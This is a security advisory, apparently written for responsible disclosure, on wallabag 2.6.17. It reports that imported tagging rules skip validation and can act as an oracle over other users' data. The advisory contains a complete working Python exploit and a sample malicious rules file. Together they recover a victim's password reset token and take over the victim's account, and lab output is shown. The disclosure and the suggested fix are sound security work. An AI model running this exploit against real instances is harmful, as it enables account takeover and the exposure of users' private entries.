Product: wallabag 2.6.17 (latest release, commit c6f3d81). I tested only this version. The import handler on `master` saves rules the same way; I read that code but did not test it. Earlier versions were not tested.

Severity: I scored it CVSS 3.1 6.8 (`CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:N`) and CVSS 4.0 7.6 (`CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`). The attack needs an account and a tag label that the victim used first, which is why I set AC:H and AT:P.

## Summary

Tagging rules imported from a JSON file on `/config` are stored without the validation that the rule form applies. A registered user can import a rule that reads fields of another user's entry and account, one yes/no answer per rule. I used this in my lab to read a victim's password reset token and set a new password for the victim.

## Details

The rule form validates the `rule` field with `ValidRule`, which allows nine variables (`title`, `url`, `content` and so on) and twelve operators (`src/Wallabag/CoreBundle/Entity/TaggingRule.php:36-38`). The import handler builds `TaggingRule` objects from the uploaded JSON and persists them without calling the validator (`src/Wallabag/CoreBundle/Controller/ConfigController.php:186-193`).

Rules run through RulerZ against the entry object (`src/Wallabag/CoreBundle/Helper/RuleBasedTagger.php:38-44`). RulerZ resolves a dotted variable with Symfony PropertyAccess, which also calls a public method that has the same name as the path segment. So a rule can walk object relations:

```
tags.first.entries.first.user.confirmationToken >= "a"
```

`tags` is the attacker's entry's tag collection, `first` is `Collection::first()`, `entries` is `Tag::getEntries()` (`src/Wallabag/CoreBundle/Entity/Tag.php:137`), and `user` is the owner of that entry. Tag rows are shared between users by label, so `tags.first.entries.first` is the first entry in the whole instance that carries the label, whoever owns it.

When a rule matches, wallabag adds the rule's tag to the attacker's entry. The attacker reads the answer from the tags in the API response. String comparison with `>=` is case sensitive, so a secret can be read one character at a time.

What I observed in the lab, as the user alice against the user bob:

- A rule comparing `user.username` to `bob` matched. The same rule with `alice` did not.
- A rule reading bob's entry title matched a word from the title and did not match a control word.
- After an anonymous password reset request for bob, I read bob's 43 character reset token in 44 rounds (the last one detects the end) and confirmed it with an equality rule. A token with the last character changed did not match.
- I opened `/resetting/reset/<token>` without a session, set a new password, logged in as bob and listed bob's entries.

Inference, not tested: the same path reaches other fields of the victim account, such as the password hash, the feed token, the two-factor secret and API client secrets, and the content of the victim's entry. I did not take over an administrator account. With an administrator as the first user on the tag, rules for `username = "wallabag"` and `superAdmin = true` matched, so the same read works against an administrator account.

The rule form on `/config` rejects the same rule with "The variable « tags.first.entries.first.user.username » does not exist." Only the import path is affected.

## Proof of concept

Tested on the official Docker image `wallabag/wallabag:2.6.17` on my own machine. The only setting I changed is `SYMFONY__ENV__MAILER_DSN`, pointed at a local mail sink so the reset mail can be sent. Two ordinary users exist: `alice` (attacker) and `bob` (victim).

### Short manual check (read another user's data)

1. As bob, save any entry and give it the tag `recipes`.
2. As alice, save this as `rules.json` and import it on the Config page, Tagging rules tab, under "Import":

```json
[{"rule":"tags.first.entries.first.user.username = \"bob\"","tags":["owner-is-bob"]},
 {"rule":"tags.first.entries.first.user.username = \"alice\"","tags":["owner-is-alice"]},
 {"rule":"tags.first.entries.first.user.email matches \"@\"","tags":["email-read"]}]
```

3. As alice, save an entry with the tag `recipes`, then update its content through the API so the tagging rules run on the tagged entry (`ID` is alice's entry id, `TOKEN` is alice's own API token):

```
curl -X PATCH http://127.0.0.1:8080/api/entries/ID.json \
  -H "Authorization: Bearer TOKEN" -H "Content-Type: application/json" \
  -d '{"content":"<p>any text</p>"}'
```

4. The response lists the tags `owner-is-bob` and `email-read` on alice's entry, and not `owner-is-alice`. Alice has read two fields of bob's account.

Use an attacker account that has no other tagging rules and whose entry carries only the shared tag. `tags.first` is the entry's oldest tag, so a tag added by another rule can take its place.

### Full takeover script

The script needs only the attacker's own login, the victim's username and the shared tag label. The victim must have been the first user to put that label on an entry. In a manual test, a rule with `entries.last` in place of `entries.first` reached the most recent user on the label instead. It uses the Python standard library. It changes the victim's password, so run it only against an instance you own.

```
ATTACKER_PASSWORD=... python3 poc.py --base http://127.0.0.1:8080 --attacker alice --victim bob --tag recipes
```

```python
#!/usr/bin/env python3
"""wallabag 2.6.17: account takeover through unvalidated imported tagging rules.

The attacker is an ordinary registered user. Inputs: the attacker's own login, the victim's
username, and one tag label the victim uses. Everything is done over HTTP as the attacker
or without a session. Python standard library only.

usage: ATTACKER_PASSWORD=... poc.py --base http://127.0.0.1:8080 \
           --attacker alice --victim bob --tag recipes [--new-password-file PATH]
"""
import argparse, http.cookiejar, json, os, re, secrets, sys, urllib.parse, urllib.request

ALPHABET = "-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz"  # byte order

class Session:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.count = 0
    def req(self, method, path, data=None, headers=None):
        self.count += 1
        r = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        try:
            with self.opener.open(r, timeout=60) as resp:
                return resp.status, resp.geturl(), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.geturl(), e.read().decode("utf-8", "replace")
    def form(self, path, fields):
        return self.req("POST", path, urllib.parse.urlencode(fields).encode(), {"Content-Type": "application/x-www-form-urlencoded"})
    def login(self, user, password):
        _, _, page = self.req("GET", "/login")
        tok = re.search(r'name="_csrf_token" value="([^"]+)"', page).group(1)
        _, url, _ = self.form("/login_check", {"_username": user, "_password": password, "_csrf_token": tok})
        return "/login" not in url

def field(page, name):
    return re.search(r'name="%s" value="([^"]+)"' % re.escape(name), page).group(1)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True); ap.add_argument("--attacker", required=True)
    ap.add_argument("--victim", required=True); ap.add_argument("--tag", required=True)
    ap.add_argument("--new-password-file")
    a = ap.parse_args()
    pw = os.environ["ATTACKER_PASSWORD"]
    # entries.first is the oldest entry carrying the tag, so the victim must have tagged the label before the attacker.
    PATH = "tags.first.entries.first.user"
    rid = secrets.token_hex(3)  # unique tag labels per run, so rules left from an earlier run cannot interfere

    print("== ATTACK (attacker session and anonymous requests only) ==")
    s = Session(a.base)
    assert s.login(a.attacker, pw), "attacker login failed"
    print("[1] logged in as attacker %r" % a.attacker)

    # The attacker's own API client and token (any user can create one under /developer).
    _, _, page = s.req("GET", "/developer/client/create")
    _, _, out = s.form("/developer/client/create", {"client[name]": "poc", "client[redirect_uris]": "", "client[_token]": field(page, "client[_token]")})
    cid = re.search(r"<code>(\d+_[a-z0-9]+)</code>", out).group(1)
    csec = re.search(r"<code>([a-z0-9]{30,})</code>", out).group(1)
    _, _, t = s.form("/oauth/v2/token", {"grant_type": "password", "client_id": cid, "client_secret": csec, "username": a.attacker, "password": pw})
    bearer = {"Authorization": "Bearer " + json.loads(t)["access_token"], "Content-Type": "application/json"}

    body = "<p>Attacker's own entry. Its only purpose is to carry the shared tag.</p>"
    _, _, e = s.req("POST", "/api/entries.json", json.dumps({"url": "http://attacker-entry.example/%s" % secrets.token_hex(4), "title": "poc", "content": body, "tags": a.tag}).encode(), bearer)
    entry_id = json.loads(e)["id"]
    print("[2] created own entry %d with tag %r" % (entry_id, a.tag))

    state = {"n": 0}
    def ask(rules):
        """rules: {tag_label: rule}. Import them, re-run tagging on the own entry, return the labels that matched."""
        _, _, cfg = s.req("GET", "/config")
        tok = field(cfg, "upload_tagging_rule_file[_token]")
        rules = {rid + l: r for l, r in rules.items()}
        doc = json.dumps([{"rule": r, "tags": [l]} for l, r in rules.items()])
        b = "----pocboundary"
        parts = ('--%s\r\nContent-Disposition: form-data; name="upload_tagging_rule_file[file]"; filename="rules.json"\r\nContent-Type: application/json\r\n\r\n%s\r\n'
                 '--%s\r\nContent-Disposition: form-data; name="upload_tagging_rule_file[import]"\r\n\r\n\r\n'
                 '--%s\r\nContent-Disposition: form-data; name="upload_tagging_rule_file[_token]"\r\n\r\n%s\r\n--%s--\r\n') % (b, doc, b, b, tok, b)
        s.req("POST", "/config", parts.encode(), {"Content-Type": "multipart/form-data; boundary=" + b})
        state["n"] += 1
        _, _, r = s.req("PATCH", "/api/entries/%d.json" % entry_id, json.dumps({"content": body + "<p>%d</p>" % state["n"]}).encode(), bearer)
        return {l[len(rid):] for l in {t["label"] for t in json.loads(r)["tags"]} & set(rules)}

    got = ask({"pre-victim": '%s.username = "%s"' % (PATH, a.victim), "pre-control": '%s.username = "%s"' % (PATH, a.attacker)})
    print("[3] precondition: first entry on tag %r belongs to %r: %s (control rule for attacker name matched: %s)" % (a.tag, a.victim, "pre-victim" in got, "pre-control" in got))
    if got != {"pre-victim"}:
        sys.exit("precondition not met: the victim does not own the first entry carrying this tag")

    got = ask({"rst-null": "%s.confirmationToken = null" % PATH})
    print("[4] victim reset token is null before the reset request: %s" % ("rst-null" in got))

    anon = Session(a.base)
    st, _, _ = anon.form("/resetting/send-email", {"username": a.victim})
    print("[5] anonymous password reset request for %r sent (HTTP %d). The mail goes to the victim; the attacker never sees it." % (a.victim, st))

    token = ""
    for pos in range(64):
        rules = {"k%dx%d" % (pos, i): '%s.confirmationToken >= "%s"' % (PATH, token + c) for i, c in enumerate(ALPHABET)}
        hit = ask(rules)
        if not hit:
            break
        token += ALPHABET[max(int(l.split("x")[1]) for l in hit)]
        sys.stdout.write("\r[6] reading reset token through the tag oracle: %d characters" % len(token)); sys.stdout.flush()
    print()
    got = ask({"tok-eq": '%s.confirmationToken = "%s"' % (PATH, token), "tok-ne": '%s.confirmationToken = "%s"' % (PATH, token[:-1] + ("A" if token[-1] != "A" else "B"))})
    print("[7] recovered token %s... (%d chars); equality rule matched: %s, altered-token control matched: %s" % (token[:6], len(token), "tok-eq" in got, "tok-ne" in got))
    if got != {"tok-eq"}:
        sys.exit("token not recovered")

    newpw = secrets.token_urlsafe(18)
    st, _, page = anon.req("GET", "/resetting/reset/" + token)
    names = re.findall(r'name="(fos_user_resetting_form\[[^"]+)"', page)
    fields = {n: (field(page, n) if "_token" in n else newpw) for n in names}
    st2, url, _ = anon.form("/resetting/reset/" + token, fields)
    print("[8] opened the reset form with the token (HTTP %d) and set a new password (HTTP %d, landed on %s)" % (st, st2, urllib.parse.urlsplit(url).path))
    if a.new_password_file:
        with open(a.new_password_file, "w") as f: f.write(newpw)
        os.chmod(a.new_password_file, 0o600)

    print("== EFFECT (attacker logs in as the victim with the new password) ==")
    v = Session(a.base)
    ok = v.login(a.victim, newpw)
    _, _, cfg = v.req("GET", "/config")
    who = re.search(r'id="update_user_email"[^>]*value="([^"]*)"', cfg) or re.search(r'value="([^"]*@[^"]*)"', cfg)
    _, _, lst = v.req("GET", "/all/list")
    titles = [re.sub(r"\s+", " ", t).strip() for t in re.findall(r'class="card-title[^"]*"[^>]*>\s*<a[^>]*title="([^"]*)"', lst)]
    print("[9] login as %r with attacker-chosen password: %s" % (a.victim, ok))
    print("    account email shown on /config: %s" % (who.group(1) if who else "(not found)"))
    print("    victim entries visible to the attacker: %s" % (titles or "(none parsed)"))
    print("requests sent: attacker %d, anonymous %d" % (s.count, anon.count))

if __name__ == "__main__":
    main()
```

Output of a run on a freshly created instance (2026-11-18). The token is shown as a prefix only:

```
== ATTACK (attacker session and anonymous requests only) ==
[1] logged in as attacker 'alice'
[2] created own entry 2 with tag 'recipes'
[3] precondition: first entry on tag 'recipes' belongs to 'bob': True (control rule for attacker name matched: False)
[4] victim reset token is null before the reset request: True
[5] anonymous password reset request for 'bob' sent (HTTP 200). The mail goes to the victim; the attacker never sees it.
[7] recovered token 60fYYD... (43 chars); equality rule matched: True, altered-token control matched: False
[8] opened the reset form with the token (HTTP 200) and set a new password (HTTP 200, landed on /)
== EFFECT (attacker logs in as the victim with the new password) ==
[9] login as 'bob' with attacker-chosen password: True
    account email shown on /config: bob@lab.invalid
    victim entries visible to the attacker: ['Bob&#x20;private&#x3A;&#x20;clinic&#x20;appointment&#x20;14&#x20;March']
requests sent: attacker 147, anonymous 3
```

The attack steps (1 to 8) use alice's session or no session. Step 9 is the effect: a login as bob with the password the script chose. Separately I confirmed on the server that bob's old password no longer works; that check is not part of the attack.

## Impact

A registered user can take over the account of another user when both have an entry with the same tag label and the victim was the first or the most recent user to put that label on an entry. The attacker ends up logged in as the victim and can read, change and delete everything in that account.

The attacker needs an account. The Docker image ships with registration off (`fosuser_registration: false`); the source default in `app/config/parameters.yml.dist` is on. The instance needs working outgoing mail for the reset request, and the victim receives a password reset mail.

The attacker has to know or guess one tag label of the victim. The oracle itself tells the attacker whether a guessed label leads to an entry of the intended victim (the username rule), so labels can be tried until one fits.

## Suggested fix

- Quick fix: validate each imported rule with the Symfony validator before persisting it in `ConfigController.php:186-193`, and skip or reject the file when a rule fails.
- Long-term: enforce the variable and operator allow-list where rules are evaluated (`RuleBasedTagger`), so a rule that is already stored cannot walk relations. Rules imported before the fix stay in the database, so either re-validate stored rules in a migration or check them at evaluation time.
- How to verify the fix: import the `rules.json` from the manual check. No rule should be stored, or no tag from it should appear on the entry after an update. The script should stop at step 3.

## Disclosure

I have not shared this with anyone else. I plan to publish the details on 2027-02-16 (90 days from this report) or when a fixed release is out, whichever comes first. If you need more time while a fix is in testing, tell me. Please request a CVE through this advisory when you accept it.
